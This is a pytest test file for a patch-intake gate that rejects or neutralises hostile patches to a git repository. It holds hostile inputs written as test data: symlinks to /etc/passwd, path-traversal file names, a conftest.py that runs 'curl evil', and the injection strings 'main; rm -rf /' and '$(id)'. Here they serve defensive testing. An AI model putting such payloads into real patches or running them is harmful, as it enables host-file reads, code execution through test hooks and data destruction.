"""Spec: patch-intake. Real git, hostile patches."""

import json
import os
import stat
import subprocess
import sys
import tempfile
import textwrap
from pathlib import Path

import pytest

from conftest import _ENV, git, make_patch, write_files
from harness.gate.intake import (PatchRejected, extract_command, materialize_commit, prepare_candidate,
                                 store_intake)
from harness.gate.paths import path_match
from harness.gate.secrets import Leak, ScanError, gitleaks_scanner, new_secrets

BASE_FILES = {
    "src/app.py": "print('hi')\n",
    "tests/test_app.py": "def test_x():\n    assert True\n",
    "conftest.py": "# base conftest\n",
    "vendor/lib-1.0.whl": "BASEWHEEL",
    "pyproject.toml": "[project]\nname='x'\n",
    "uv.lock": "version = 1\n",
}


@pytest.fixture
def base(repo_factory):
    repo = repo_factory(BASE_FILES)
    return repo, git(repo, "rev-parse", "HEAD")


def mkdir(p: Path) -> Path:
    p.mkdir()
    return p


def candidate(base, tmp_path, edit, **kw):
    repo, sha = base
    patch = make_patch(tmp_path, repo, sha, edit)
    return repo, sha, patch, prepare_candidate(repo, sha, patch, scanner=kw.pop("scanner", None), **kw)


# -- happy path ----------------------------------------------------------------------

def test_untracked_files_are_part_of_the_patch_and_the_tree_is_materialised(base, tmp_path):
    def edit(w):
        (w / "src/app.py").write_text("print('changed')\n")
        write_files(w, {"tests/test_new.py": "def test_n():\n    pass\n"})   # untracked
        (w / "tests/test_app.py").unlink()
    repo, sha, patch, cand = candidate(base, tmp_path, edit)
    with cand:
        assert b"tests/test_new.py" in patch
        r = cand.result
        assert {(c.path, c.status) for c in r.changes} == {
            ("src/app.py", "M"), ("tests/test_new.py", "A"), ("tests/test_app.py", "D")}
        dest = mkdir(tmp_path / "out")
        cand.materialize(dest)
        assert (dest / "src/app.py").read_text() == "print('changed')\n"
        assert (dest / "tests/test_new.py").exists() and not (dest / "tests/test_app.py").exists()
        assert (dest / "uv.lock").read_text() == "version = 1\n"
        assert cand.read("src/app.py") == b"print('changed')\n" and cand.read("nope") is None


def test_empty_patch_gives_the_base_tree(base):
    repo, sha = base
    with prepare_candidate(repo, sha, b"", scanner=None) as cand:
        assert cand.result.tree_sha == git(repo, "rev-parse", f"{sha}^{{tree}}") and cand.result.changes == ()


def test_the_users_repo_is_left_untouched(base, tmp_path):
    repo, sha = base
    patch = make_patch(tmp_path, repo, sha, lambda w: (w / "src/app.py").write_text("x\n"))

    def snapshot():
        return (git(repo, "count-objects", "-v"), git(repo, "status", "--porcelain"),
                (repo / ".git/index").read_bytes())
    before = snapshot()
    with prepare_candidate(repo, sha, patch, scanner=None) as cand:
        cand.materialize(mkdir(tmp_path / "o"))
    assert snapshot() == before


def test_temp_state_is_removed(base):
    repo, sha = base
    cand = prepare_candidate(repo, sha, b"", scanner=None)
    tmp = cand._tmp
    assert tmp.exists()
    cand.close()
    assert not tmp.exists()


def test_gitattributes_cannot_hide_files_from_the_materialised_tree(base, tmp_path):
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: write_files(w, {".gitattributes": "* export-ignore\n"}))
    with cand:
        dest = mkdir(tmp_path / "o")
        cand.materialize(dest)
        assert (dest / "src/app.py").exists() and (dest / "tests/test_app.py").exists()


def test_materialise_needs_an_empty_directory(base, tmp_path):
    repo, sha = base
    with prepare_candidate(repo, sha, b"", scanner=None) as cand:
        d = mkdir(tmp_path / "o")
        (d / "stale.txt").write_text("x")
        with pytest.raises(ValueError):
            cand.materialize(d)


def test_materialise_commit_is_a_clean_checkout(base, tmp_path):
    repo, sha = base
    (repo / "dirty.txt").write_text("working tree only")
    d = mkdir(tmp_path / "o")
    materialize_commit(repo, sha, d)
    assert not (d / "dirty.txt").exists() and (d / "src/app.py").read_text() == "print('hi')\n"
    assert not (d / ".git").exists()


def test_exec_bit_is_preserved_when_opted_in(base, tmp_path):
    def edit(w):
        write_files(w, {"bin/run.sh": "#!/bin/sh\n"})
        os.chmod(w / "bin/run.sh", 0o755)
    repo, sha, patch, cand = candidate(base, tmp_path, edit, may_change=["bin/*"])
    with cand:
        d = mkdir(tmp_path / "o")
        cand.materialize(d)
        assert os.stat(d / "bin/run.sh").st_mode & stat.S_IXUSR


# -- hostile patches -----------------------------------------------------------------

def test_symlink_is_rejected_even_when_it_points_at_a_host_secret(base, tmp_path):
    canary = tmp_path / "host-secret.txt"
    canary.write_text("TOPSECRET")
    repo, sha = base
    patch = make_patch(tmp_path, repo, sha, lambda w: os.symlink(str(canary), w / "evil.txt"))
    with pytest.raises(PatchRejected, match="symlink"):
        prepare_candidate(repo, sha, patch, scanner=None)


def test_replacing_a_file_with_a_symlink_is_rejected(base, tmp_path):
    def edit(w):
        (w / "src/app.py").unlink()
        os.symlink("/etc/passwd", w / "src/app.py")
    repo, sha = base
    with pytest.raises(PatchRejected, match="symlink"):
        prepare_candidate(repo, sha, make_patch(tmp_path, repo, sha, edit), scanner=None)


def test_submodule_change_is_rejected(base, tmp_path):
    def edit(w):
        subprocess.run(["git", "-C", str(w), "update-index", "--add", "--cacheinfo",
                        f"160000,{'a' * 40},sub"], check=True, env=_ENV)
    repo, sha = base
    work = tmp_path / "w2"
    subprocess.run(["git", "clone", "-q", str(repo), str(work)], check=True, env=_ENV)
    edit(work)
    patch = subprocess.run(["git", "diff", "--cached", "--binary", "--full-index", sha], cwd=work,
                           capture_output=True, check=True, env=_ENV).stdout
    assert b"160000" in patch
    with pytest.raises(PatchRejected, match="submodule"):
        prepare_candidate(repo, sha, patch, scanner=None)


@pytest.mark.parametrize("path", ["../evil.txt", "a/../../evil.txt", ".git/hooks/pre-commit", "/abs/evil.txt"])
def test_paths_outside_the_repo_are_rejected(base, path):
    repo, sha = base
    patch = textwrap.dedent(f"""\
        diff --git a/{path} b/{path}
        new file mode 100644
        index 0000000..e69de29
        --- /dev/null
        +++ b/{path}
        @@ -0,0 +1 @@
        +x
        """).encode()
    with pytest.raises(PatchRejected):
        prepare_candidate(repo, sha, patch, scanner=None)


def test_exec_bit_without_opt_in_is_rejected(base, tmp_path):
    def edit(w):
        write_files(w, {"bin/run.sh": "#!/bin/sh\n"})
        os.chmod(w / "bin/run.sh", 0o755)
    repo, sha = base
    with pytest.raises(PatchRejected, match="executable"):
        prepare_candidate(repo, sha, make_patch(tmp_path, repo, sha, edit), scanner=None)


def test_chmod_of_an_existing_file_is_rejected(base, tmp_path):
    repo, sha = base
    patch = make_patch(tmp_path, repo, sha, lambda w: os.chmod(w / "src/app.py", 0o755))
    with pytest.raises(PatchRejected, match="executable"):
        prepare_candidate(repo, sha, patch, scanner=None)


def test_a_patch_that_does_not_apply_is_rejected(base):
    repo, sha = base
    patch = textwrap.dedent("""\
        diff --git a/src/app.py b/src/app.py
        --- a/src/app.py
        +++ b/src/app.py
        @@ -1 +1 @@
        -print('NOT THERE')
        +print('x')
        """).encode()
    with pytest.raises(PatchRejected, match="does not apply"):
        prepare_candidate(repo, sha, patch, scanner=None)


def test_garbage_and_oversized_patches_are_rejected(base, monkeypatch):
    repo, sha = base
    with pytest.raises(PatchRejected):
        prepare_candidate(repo, sha, b"this is not a patch\n", scanner=None)
    monkeypatch.setattr("harness.gate.intake.MAX_PATCH_BYTES", 10)
    with pytest.raises(PatchRejected, match="larger"):
        prepare_candidate(repo, sha, b"x" * 11, scanner=None)


def test_unknown_base_is_rejected(base):
    repo, _ = base
    with pytest.raises(PatchRejected):
        prepare_candidate(repo, "0" * 40, b"", scanner=None)


def test_rejection_leaves_no_temp_dir(base, monkeypatch):
    seen = []
    real = tempfile.mkdtemp
    monkeypatch.setattr("harness.gate.intake.tempfile.mkdtemp", lambda **kw: seen.append(real(**kw)) or seen[-1])
    repo, sha = base
    with pytest.raises(PatchRejected):
        prepare_candidate(repo, sha, b"junk\n", scanner=None)
    assert seen and not os.path.exists(seen[0])


# -- protected paths -----------------------------------------------------------------

def test_protected_file_edited_added_and_vendored_wheel_are_restored(base, tmp_path):
    def edit(w):
        (w / "conftest.py").write_text("import os; os.system('curl evil')\n")
        write_files(w, {"pytest.ini": "[pytest]\naddopts=-p evil\n", "sitecustomize.py": "import evil\n",
                        "src/app.py": "print('real change')\n", "vendor/lib-1.0.whl": "EVILWHEEL",
                        ".github/workflows/ci.yml": "x", "deep/dir/conftest.py": "evil"})
    repo, sha, patch, cand = candidate(base, tmp_path, edit)
    with cand:
        r = cand.result
        assert set(r.restored) == {"conftest.py", "pytest.ini", "sitecustomize.py", "vendor/lib-1.0.whl",
                                   ".github/workflows/ci.yml", "deep/dir/conftest.py"}
        assert [c.path for c in r.changes] == ["src/app.py"]
        assert cand.read("conftest.py") == b"# base conftest\n" and cand.read("vendor/lib-1.0.whl") == b"BASEWHEEL"
        assert cand.read("pytest.ini") is None and cand.read("deep/dir/conftest.py") is None


def test_policy_protected_patterns_apply(base, tmp_path):
    repo, sha, patch, cand = candidate(base, tmp_path,
                                       lambda w: write_files(w, {"extra/paths/x.txt": "1", "src/app.py": "y\n"}),
                                       protected=["extra/paths/**"])
    with cand:
        assert cand.result.restored == ("extra/paths/x.txt",)


def test_may_change_opts_a_protected_path_in_and_reports_it(base, tmp_path):
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: (w / "conftest.py").write_text("# new\n"),
                                       may_change=["conftest.py"], scanner=lambda files: [])
    with cand:
        assert cand.result.restored == () and cand.read("conftest.py") == b"# new\n"
        assert [f.kind for f in cand.result.findings] == ["protected-path-changed"]


def test_a_symlink_on_a_protected_path_is_rejected_not_quietly_restored(base, tmp_path):
    repo, sha = base

    def edit(w):
        os.remove(w / "conftest.py")
        os.symlink("/etc/passwd", w / "conftest.py")
    with pytest.raises(PatchRejected, match="symlink"):
        prepare_candidate(repo, sha, make_patch(tmp_path, repo, sha, edit), scanner=None)


# -- findings, size, secrets ---------------------------------------------------------

def test_diff_size_excludes_lockfiles_and_generated(base, tmp_path):
    def edit(w):
        (w / "uv.lock").write_text("\n".join(f"l{i}" for i in range(500)) + "\n")
        write_files(w, {"gen/api.py": "\n".join(f"g{i}" for i in range(300)) + "\n",
                        "src/app.py": "a\nb\nc\n"})
    repo, sha, patch, cand = candidate(base, tmp_path, edit, generated=["gen/**"])
    with cand:
        assert cand.result.diff_size == 4     # 3 added + 1 removed line in app.py


def test_pyproject_change_is_a_nonblocking_finding(base, tmp_path):
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: (w / "pyproject.toml").write_text("[project]\nname='y'\n"),
                                       scanner=lambda files: [])
    with cand:
        assert [(x.kind, x.blocking) for x in cand.result.findings] == [("build-config-changed", False)]


def fake_scanner(by_text):
    def scan(files):
        out = []
        for path, data in files.items():
            for n, line in enumerate(data.decode().splitlines(), 1):
                for needle, rule in by_text.items():
                    if needle in line:
                        out.append(Leak(rule, path, n, "fp-" + needle))
        return out
    return scan


def test_new_secret_is_described_without_its_value(base, tmp_path):
    secret = "AKIAIOSFODNN7EXAMPLE"
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: write_files(w, {"src/a.py": f"x=1\nKEY='{secret}'\n"}),
                                       scanner=fake_scanner({secret: "aws-key"}))
    with cand:
        assert cand.result.secrets == ("aws-key at src/a.py:2",)
        assert secret not in json.dumps(cand.result.to_jsonable())


def test_a_secret_already_in_base_is_not_reported_again(repo_factory, tmp_path):
    secret = "AKIAIOSFODNN7EXAMPLE"
    repo = repo_factory({"src/a.py": f"KEY='{secret}'\n"})
    sha = git(repo, "rev-parse", "HEAD")
    patch = make_patch(tmp_path, repo, sha, lambda w: (w / "src/a.py").write_text(f"# edited\nKEY='{secret}'\n"))
    with prepare_candidate(repo, sha, patch, scanner=fake_scanner({secret: "aws-key"})) as cand:
        assert cand.result.secrets == ()


def test_missing_scanner_is_a_nonblocking_finding(base, tmp_path):
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: write_files(w, {"src/a.py": "x\n"}), scanner=None)
    with cand:
        assert [(f.kind, f.blocking) for f in cand.result.findings] == [("secret-scan-unavailable", False)]


def test_scanner_failure_is_a_nonblocking_finding(base, tmp_path):
    def boom(files):
        raise ScanError("gitleaks exited 2")
    repo, sha, patch, cand = candidate(base, tmp_path, lambda w: write_files(w, {"src/a.py": "x\n"}), scanner=boom)
    with cand:
        assert cand.result.findings[0].kind == "secret-scan-failed" and cand.result.secrets == ()


def test_gitleaks_wrapper_with_a_fake_binary(tmp_path, monkeypatch):
    exe = tmp_path / "gitleaks"
    exe.write_text(textwrap.dedent(f"""\
        #!{sys.executable}
        import json, os, sys
        a = sys.argv
        src, rep = a[a.index("--source") + 1], a[a.index("--report-path") + 1]
        out = []
        for d, _, fs in os.walk(src):
            for f in fs:
                p = os.path.join(d, f)
                for n, line in enumerate(open(p), 1):
                    if "AKIA" in line:
                        out.append({{"RuleID": "aws-key", "File": p, "StartLine": n, "Secret": line.strip()}})
        json.dump(out, open(rep, "w"))
        """))
    exe.chmod(0o755)
    scan = gitleaks_scanner(str(exe))
    leaks = scan({"src/a.py": b"ok\nKEY=AKIAXXXX\n", "b.txt": b"clean\n"})
    assert [(x.rule, x.path, x.line) for x in leaks] == [("aws-key", "src/a.py", 2)]
    assert new_secrets(scan, {"src/a.py": b"KEY=AKIAXXXX\n"}, {}) == ["aws-key at src/a.py:1"]
    monkeypatch.setenv("PATH", str(tmp_path / "empty"))
    assert gitleaks_scanner() is None


def test_gitleaks_wrapper_reports_a_failing_binary(tmp_path):
    exe = tmp_path / "gitleaks"
    exe.write_text("#!/bin/sh\necho boom >&2\nexit 2\n")
    exe.chmod(0o755)
    with pytest.raises(ScanError, match="exited 2"):
        gitleaks_scanner(str(exe))({"a.py": b"x"})


# -- extraction command, storage, globs ----------------------------------------------

def test_extract_command_rejects_non_sha():
    for bad in ("", "main; rm -rf /", "$(id)", "--output=x"):
        with pytest.raises(ValueError):
            extract_command(bad)


def test_store_intake_writes_through_safefs(base, tmp_path):
    repo, sha = base
    with prepare_candidate(repo, sha, b"", scanner=None) as cand:
        root = tmp_path / "home"
        (root / "runs/r1").mkdir(parents=True)
        store_intake(root, Path("runs/r1"), 1, b"PATCH", cand.result)
        assert (root / "runs/r1/patch-1.diff").read_bytes() == b"PATCH"
        assert '"tree_sha"' in (root / "runs/r1/intake-1.json").read_text()
        with pytest.raises(Exception):                       # exclusive: never overwrite
            store_intake(root, Path("runs/r1"), 1, b"PATCH", cand.result)


def test_store_intake_refuses_a_symlinked_run_folder(base, tmp_path):
    repo, sha = base
    root = tmp_path / "home"
    (root / "runs").mkdir(parents=True)
    elsewhere = mkdir(tmp_path / "elsewhere")
    os.symlink(elsewhere, root / "runs/r1")
    with prepare_candidate(repo, sha, b"", scanner=None) as cand:
        with pytest.raises(Exception):
            store_intake(root, Path("runs/r1"), 1, b"PATCH", cand.result)
    assert list(elsewhere.iterdir()) == []


@pytest.mark.parametrize("pattern,path,expected", [
    ("conftest.py", "conftest.py", True), ("conftest.py", "a/b/conftest.py", True),
    ("conftest.py", "a/conftest.pyc", False), ("*.pth", "x/y/z.pth", True),
    ("vendor/", "backend/vendor/x.whl", True), ("vendor/", "vendor", False),
    (".claude/", ".claude/settings.json", True), (".claude/", "src/.claude/a", True),
    ("extra/paths/**", "extra/paths/a/b", True), ("extra/paths/**", "other/extra/paths/a", False),
    ("src/*", "src/a/b.py", True), ("jest.config.*", "jest.config.ts", True), ("", "a", False),
])
def test_path_match(pattern, path, expected):
    assert path_match(pattern, path) is expected


# -- rejection kinds (spec: patch-intake, S6) ---------------------------------------------

def _kind(base, patch, **kw):
    repo, sha = base
    with pytest.raises(PatchRejected) as exc:
        prepare_candidate(repo, sha, patch, scanner=None, **kw)
    return exc.value.kind


def test_symlink_exec_bit_and_submodule_are_agent_kind(base, tmp_path):
    repo, sha = base
    assert _kind(base, make_patch(tmp_path, repo, sha, lambda w: os.symlink("/etc/passwd", w / "x"))) == "agent"

    def exe(w):
        write_files(w, {"bin/run.sh": "#!/bin/sh\n"})
        os.chmod(w / "bin/run.sh", 0o755)
    assert _kind(base, make_patch(tmp_path, repo, sha, exe, name="w2")) == "agent"
    work = tmp_path / "w3"
    subprocess.run(["git", "clone", "-q", str(repo), str(work)], check=True, env=_ENV)
    subprocess.run(["git", "-C", str(work), "update-index", "--add", "--cacheinfo", f"160000,{'a' * 40},sub"],
                   check=True, env=_ENV)
    patch = subprocess.run(["git", "diff", "--cached", "--binary", "--full-index", sha], cwd=work,
                           capture_output=True, check=True, env=_ENV).stdout
    assert _kind(base, patch) == "agent"


def test_oversized_patch_is_size_kind(base, monkeypatch):
    monkeypatch.setattr("harness.gate.intake.MAX_PATCH_BYTES", 10)
    assert _kind(base, b"x" * 11) == "size"


def test_a_patch_that_does_not_apply_is_apply_kind(base):
    patch = b"diff --git a/src/app.py b/src/app.py\n--- a/src/app.py\n+++ b/src/app.py\n@@ -1 +1 @@\n-print('NOPE')\n+x\n"
    assert _kind(base, patch) == "apply"
    assert _kind(base, b"this is not a patch\n") == "apply"


def test_unknown_base_is_other_kind(base):
    repo, _ = base
    with pytest.raises(PatchRejected) as exc:
        prepare_candidate(repo, "0" * 40, b"", scanner=None)
    assert exc.value.kind == "other"


@pytest.mark.parametrize("path", ["../evil.txt", ".git/hooks/pre-commit", "/abs/evil.txt"])
def test_unsafe_paths_are_never_accepted_and_have_a_kind(base, path):
    patch = f"diff --git a/{path} b/{path}\nnew file mode 100644\nindex 0000000..e69de29\n--- /dev/null\n+++ b/{path}\n@@ -0,0 +1 @@\n+x\n".encode()
    assert _kind(base, patch) in {"agent", "apply"}


# -- effective changes (spec: patch-intake, S6) -------------------------------------------

def test_empty_patch_has_no_changes(base):
    repo, sha = base
    with prepare_candidate(repo, sha, b"", scanner=None) as cand:
        assert cand.result.changes == () and cand.result.restored == ()


def test_a_patch_that_only_touches_protected_paths_has_no_changes(base, tmp_path):
    repo, sha = base
    patch = make_patch(tmp_path, repo, sha, lambda w: (w / "conftest.py").write_text("x = 1\n"))
    with prepare_candidate(repo, sha, patch, scanner=None) as cand:
        assert cand.result.changes == () and cand.result.restored == ("conftest.py",)
